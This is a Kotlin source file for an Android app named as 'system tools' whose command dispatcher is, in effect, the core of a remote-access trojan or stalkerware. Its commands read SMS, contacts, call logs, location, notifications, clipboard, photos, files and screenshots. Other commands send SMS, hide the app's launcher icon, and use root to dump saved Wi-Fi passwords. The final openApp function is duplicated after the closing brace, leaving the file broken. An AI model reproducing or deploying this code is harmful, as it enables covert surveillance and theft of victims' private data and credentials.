package com.sohan.systemtools

import android.content.ClipboardManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.location.LocationManager
import android.net.Uri
import android.os.BatteryManager
import android.os.Build
import android.os.VibrationEffect
import android.os.Vibrator
import android.provider.MediaStore
import android.provider.Settings
import android.telephony.SmsManager
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.File

object Commands {
    fun execute(ctx: Context, cmd: String, args: JSONObject): JSONObject {
        return when (cmd) {
            "ping" -> JSONObject().put("pong", System.currentTimeMillis())
            "get_battery" -> getBattery(ctx)
            "get_photos" -> getPhotos(ctx, args.optInt("limit", 10), args.optInt("quality", 85))
            "get_notifications" -> getNotifications()
            "clear_notifications" -> clearNotifications()
            "get_sms" -> getSms(ctx)
            "get_contacts" -> getContacts(ctx)
            "get_calllog" -> getCallLog(ctx)
            "get_location" -> getLocation(ctx)
            "get_apps" -> getApps(ctx)
            "screenshot" -> takeScreenshot()
            "camera_front" -> launchCamera(ctx, true)
            "camera_back" -> launchCamera(ctx, false)
            "hide_app" -> hideApp(ctx)
            "show_app" -> showApp(ctx)
            "clipboard" -> getClipboard(ctx)
            "volume" -> controlVolume(ctx, args)
            "vibrate" -> vibrate(ctx)
            "sms_send" -> sendSms(ctx, args)
            "video_url" -> playVideoUrl(ctx, args)
            "file_list" -> listFiles(args.optString("path", "/sdcard"))
            "file_download" -> downloadFile(args.optString("path", ""))
            "uninstall_app" -> uninstallApp(ctx, args)
            "notify" -> showNotification(ctx, args)
            "wallpaper" -> setWallpaper(ctx, args)
            "wifi_passwords" -> getWifiPasswords()
            "open_app" -> openApp(ctx, args)
            else -> JSONObject().put("error", "unknown command: $cmd")
        }
    }

    private fun getBattery(ctx: Context): JSONObject {
        val intent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val level = intent?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
        val scale = intent?.getIntExtra(BatteryManager.EXTRA_SCALE, 100) ?: 100
        val status = intent?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1
        val charging = status == BatteryManager.BATTERY_STATUS_CHARGING || status == BatteryManager.BATTERY_STATUS_FULL
        val pct = if (scale > 0) level * 100 / scale else 0
        return JSONObject().put("level", pct).put("charging", charging)
    }

    private fun getPhotos(ctx: Context, limit: Int, quality: Int): JSONObject {
        val list = JSONArray()
        val uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI
        val proj = arrayOf(
            MediaStore.Images.Media._ID, MediaStore.Images.Media.DISPLAY_NAME,
            MediaStore.Images.Media.DATE_ADDED, MediaStore.Images.Media.SIZE
        )
        val cursor = ctx.contentResolver.query(uri, proj, null, null, "${MediaStore.Images.Media.DATE_ADDED} DESC")
        cursor?.use {
            var count = 0
            while (it.moveToNext() && count < limit) {
                val id = it.getLong(it.getColumnIndexOrThrow(MediaStore.Images.Media._ID))
                val name = it.getString(it.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME))
                val size = it.getLong(it.getColumnIndexOrThrow(MediaStore.Images.Media.SIZE))
                val added = it.getLong(it.getColumnIndexOrThrow(MediaStore.Images.Media.DATE_ADDED))
                val thumb = getThumbBase64(ctx, id, quality)
                list.put(JSONObject().put("id", id).put("name", name).put("size", size).put("added", added).put("thumb", thumb))
                count++
            }
        }
        return JSONObject().put("count", list.length()).put("photos", list)
    }

    private fun getThumbBase64(ctx: Context, imageId: Long, quality: Int): String {
        try {
            val thumbUri = android.content.ContentUris.withAppendedId(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, imageId)
            val opts = BitmapFactory.Options()
            opts.inSampleSize = 2
            val bmp = ctx.contentResolver.openInputStream(thumbUri)?.use {
                BitmapFactory.decodeStream(it, null, opts)
            } ?: return ""
            val maxDim = 800
            val scale = minOf(maxDim.toFloat() / bmp.width, maxDim.toFloat() / bmp.height, 1f)
            val scaled = if (scale < 1f) Bitmap.createScaledBitmap(bmp, (bmp.width * scale).toInt(), (bmp.height * scale).toInt(), true) else bmp
            val baos = ByteArrayOutputStream()
            scaled.compress(Bitmap.CompressFormat.JPEG, quality, baos)
            return Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP)
        } catch (e: Exception) { return "" }
    }

    private fun getNotifications(): JSONObject {
        val arr = JSONArray()
        for (n in NotificationListener.recent) {
            arr.put(JSONObject().put("app", n.packageName).put("title", n.title).put("text", n.text).put("time", n.time))
        }
        return JSONObject().put("count", arr.length()).put("notifications", arr)
    }

    private fun clearNotifications(): JSONObject {
        NotificationListener.clearAll()
        return JSONObject().put("ok", true)
    }

    private fun getSms(ctx: Context): JSONObject {
        val arr = JSONArray()
        try {
            val cursor = ctx.contentResolver.query(
                android.provider.Telephony.Sms.CONTENT_URI,
                arrayOf("address", "body", "date"), null, null, "date DESC LIMIT 30"
            )
            cursor?.use {
                while (it.moveToNext()) {
                    arr.put(JSONObject().put("from", it.getString(0)).put("body", it.getString(1)).put("date", it.getLong(2)))
                }
            }
        } catch (e: Exception) {}
        return JSONObject().put("count", arr.length()).put("sms", arr)
    }

    private fun getContacts(ctx: Context): JSONObject {
        val arr = JSONArray()
        try {
            val cursor = ctx.contentResolver.query(
                android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER
                ), null, null, null
            )
            cursor?.use {
                var count = 0
                while (it.moveToNext() && count < 50) {
                    arr.put(JSONObject().put("name", it.getString(0)).put("number", it.getString(1)))
                    count++
                }
            }
        } catch (e: Exception) {}
        return JSONObject().put("count", arr.length()).put("contacts", arr)
    }

    private fun getCallLog(ctx: Context): JSONObject {
        val arr = JSONArray()
        try {
            val cursor = ctx.contentResolver.query(
                android.provider.CallLog.Calls.CONTENT_URI,
                arrayOf(
                    android.provider.CallLog.Calls.NUMBER, android.provider.CallLog.Calls.TYPE,
                    android.provider.CallLog.Calls.DATE, android.provider.CallLog.Calls.DURATION
                ), null, null, "date DESC LIMIT 30"
            )
            cursor?.use {
                while (it.moveToNext()) {
                    arr.put(JSONObject().put("number", it.getString(0)).put("type", it.getInt(1)).put("date", it.getLong(2)).put("duration", it.getLong(3)))
                }
            }
        } catch (e: Exception) {}
        return JSONObject().put("count", arr.length()).put("calls", arr)
    }

    private fun getLocation(ctx: Context): JSONObject {
        try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            if (loc != null) {
                return JSONObject().put("lat", loc.latitude).put("lng", loc.longitude).put("acc", loc.accuracy)
            }
        } catch (e: Exception) {}
        return JSONObject().put("error", "no location")
    }

    private fun getApps(ctx: Context): JSONObject {
        val arr = JSONArray()
        try {
            val pm = ctx.packageManager
            for (p in pm.getInstalledPackages(0)) {
                arr.put(JSONObject().put("package", p.packageName).put("app", p.applicationInfo?.loadLabel(pm)?.toString() ?: ""))
            }
        } catch (e: Exception) {}
        return JSONObject().put("count", arr.length()).put("apps", arr)
    }

    private fun takeScreenshot(): JSONObject {
        try {
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) return JSONObject().put("error", "Android 11+")
            val bmp = ScreenshotService.capture() ?: return JSONObject().put("error", "Enable Accessibility")
            val maxDim = 720
            val scale = minOf(maxDim.toFloat() / bmp.width, maxDim.toFloat() / bmp.height, 1f)
            val scaled = if (scale < 1f) Bitmap.createScaledBitmap(bmp, (bmp.width * scale).toInt(), (bmp.height * scale).toInt(), true) else bmp
            val baos = ByteArrayOutputStream()
            scaled.compress(Bitmap.CompressFormat.JPEG, 85, baos)
            return JSONObject().put("image", Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP))
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }

    private fun launchCamera(ctx: Context, front: Boolean): JSONObject {
        try {
            val i = Intent(ctx, CameraActivity::class.java)
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
            i.putExtra("front", front)
            ctx.startActivity(i)
            return JSONObject().put("ok", true).put("info", "camera starting")
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }

    private fun hideApp(ctx: Context): JSONObject {
        try {
            val pm = ctx.packageManager
            val cn = ComponentName(ctx, MainActivity::class.java)
            pm.setComponentEnabledSetting(cn, PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP)
            return JSONObject().put("ok", true)
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }

    private fun showApp(ctx: Context): JSONObject {
        try {
            val pm = ctx.packageManager
            val cn = ComponentName(ctx, MainActivity::class.java)
            pm.setComponentEnabledSetting(cn, PackageManager.COMPONENT_ENABLED_STATE_ENABLED, PackageManager.DONT_KILL_APP)
            return JSONObject().put("ok", true)
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }

    // ==== NEW COMMANDS ====

    private fun getClipboard(ctx: Context): JSONObject {
        try {
            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            val clip = cm.primaryClip
            if (clip != null && clip.itemCount > 0) {
                val text = clip.getItemAt(0).text?.toString() ?: ""
                return JSONObject().put("text", text)
            }
            return JSONObject().put("text", "")
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }

    private fun controlVolume(ctx: Context, args: JSONObject): JSONObject {
        try {
            val am = ctx.getSystemService(Context.AUDIO_SERVICE) as android.media.AudioManager
            if (args.optBoolean("up", false)) {
                am.adjustStreamVolume(android.media.AudioManager.STREAM_MUSIC, android.media.AudioManager.ADJUST_RAISE, android.media.AudioManager.FLAG_SHOW_UI)
            } else if (args.optBoolean("down", false)) {
                am.adjustStreamVolume(android.media.AudioManager.STREAM_MUSIC, android.media.AudioManager.ADJUST_LOWER, android.media.AudioManager.FLAG_SHOW_UI)
            }
            val cur = am.getStreamVolume(android.media.AudioManager.STREAM_MUSIC)
            val max = am.getStreamMaxVolume(android.media.AudioManager.STREAM_MUSIC)
            return JSONObject().put("volume", cur).put("max", max)
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }

    private fun vibrate(ctx: Context): JSONObject {
        try {
            val v = ctx.getSystemService(Context.VIBRATOR_SERVICE) as Vibrator
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                v.vibrate(VibrationEffect.createOneShot(1000, VibrationEffect.DEFAULT_AMPLITUDE))
            } else {
                @Suppress("DEPRECATION")
                v.vibrate(1000)
            }
            return JSONObject().put("ok", true)
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }

    private fun sendSms(ctx: Context, args: JSONObject): JSONObject {
        try {
            val to = args.optString("to", "")
            val body = args.optString("body", "")
            if (to.isEmpty() || body.isEmpty()) return JSONObject().put("error", "to/body missing")
            val sm = SmsManager.getDefault()
            sm.sendTextMessage(to, null, body, null, null)
            return JSONObject().put("ok", true)
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }

    private fun playVideoUrl(ctx: Context, args: JSONObject): JSONObject {
        try {
            val url = args.optString("url", "")
            if (url.isEmpty()) return JSONObject().put("error", "url missing")
            val i = Intent(Intent.ACTION_VIEW)
            i.setDataAndType(Uri.parse(url), "video/*")
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i)
            return JSONObject().put("ok", true)
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }

    private fun listFiles(path: String): JSONObject {
        val arr = JSONArray()
        try {
            val dir = File(path)
            if (!dir.exists() || !dir.isDirectory) return JSONObject().put("error", "not a directory")
            val files = dir.listFiles() ?: return JSONObject().put("count", 0).put("files", arr)
            val sorted = files.sortedWith(compareBy({ !it.isDirectory }, { it.name.lowercase() }))
            for (f in sorted.take(100)) {
                arr.put(JSONObject()
                    .put("name", f.name)
                    .put("path", f.absolutePath)
                    .put("isDir", f.isDirectory)
                    .put("size", if (f.isDirectory) 0 else f.length())
                )
            }
            return JSONObject().put("path", path).put("count", arr.length()).put("files", arr)
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }

    private fun downloadFile(path: String): JSONObject {
        try {
            val f = File(path)
            if (!f.exists() || f.isDirectory) return JSONObject().put("error", "file not found")
            val maxSize = 500_000
            if (f.length() > maxSize) return JSONObject().put("error", "file too large (max 500KB)")
            val bytes = f.readBytes()
            return JSONObject().put("name", f.name).put("size", f.length()).put("data", Base64.encodeToString(bytes, Base64.NO_WRAP))
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }

    private fun uninstallApp(ctx: Context, args: JSONObject): JSONObject {
        try {
            val pkg = args.optString("package", "")
            if (pkg.isEmpty()) return JSONObject().put("error", "package missing")
            val i = Intent(Intent.ACTION_UNINSTALL_PACKAGE, Uri.parse("package:$pkg"))
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i)
            return JSONObject().put("ok", true)
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }

    private fun showNotification(ctx: Context, args: JSONObject): JSONObject {
        try {
            val title = args.optString("title", "System")
            val body = args.optString("body", "Hello")
            val chId = "notif"
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                val nm = ctx.getSystemService(Context.NOTIFICATION_SERVICE) as android.app.NotificationManager
                nm.createNotificationChannel(android.app.NotificationChannel(chId, "System", android.app.NotificationManager.IMPORTANCE_DEFAULT))
            }
            val notif = androidx.core.app.NotificationCompat.Builder(ctx, chId)
                .setContentTitle(title).setContentText(body)
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .setAutoCancel(true).build()
            val nm = ctx.getSystemService(Context.NOTIFICATION_SERVICE) as android.app.NotificationManager
            nm.notify(9876, notif)
            return JSONObject().put("ok", true)
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }

    private fun setWallpaper(ctx: Context, args: JSONObject): JSONObject {
        try {
            val b64 = args.optString("image", "")
            if (b64.isEmpty()) return JSONObject().put("error", "image missing")
            val bytes = Base64.decode(b64, Base64.DEFAULT)
            val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size) ?: return JSONObject().put("error", "decode failed")
            val wm = android.app.WallpaperManager.getInstance(ctx)
            wm.setBitmap(bmp)
            return JSONObject().put("ok", true)
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }

    private fun getWifiPasswords(): JSONObject {
        val arr = JSONArray()
        try {
            val p = Runtime.getRuntime().exec(arrayOf("su", "-c", "cat /data/misc/wifi/WifiConfigStore.xml"))
            val out = p.inputStream.bufferedReader().readText()
            val regex = Regex("<string name=\"SSID\">(.*?)</string>.*?<string name=\"PreSharedKey\">(.*?)</string>", RegexOption.DOT_MATCHES_ALL)
            regex.findAll(out).forEach {
                arr.put(JSONObject().put("ssid", it.groupValues[1]).put("pass", it.groupValues[2]))
            }
            p.waitFor()
        } catch (e: Exception) {
            return JSONObject().put("error", "root required: ${e.message}")
        }
        return JSONObject().put("count", arr.length()).put("networks", arr)
    }

    private fun openApp(ctx: Context, args: JSONObject): JSONObject {
        try {
            val pkg = args.optString("package", "")
            if (pkg.isEmpty()) return JSONObject().put("error", "package missing")
            val i = ctx.packageManager.getLaunchIntentForPackage(pkg)
                ?: return JSONObject().put("error", "app not found")
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i)
            return JSONObject().put("ok", true)
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }
}

    private fun openApp(ctx: Context, args: JSONObject): JSONObject {
        try {
            val pkg = args.optString("package", "")
            if (pkg.isEmpty()) return JSONObject().put("error", "package missing")
            val i = ctx.packageManager.getLaunchIntentForPackage(pkg)
                ?: return JSONObject().put("error", "app not found")
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i)
            return JSONObject().put("ok", true)
        } catch (e: Exception) { return JSONObject().put("error", e.message ?: "error") }
    }
}
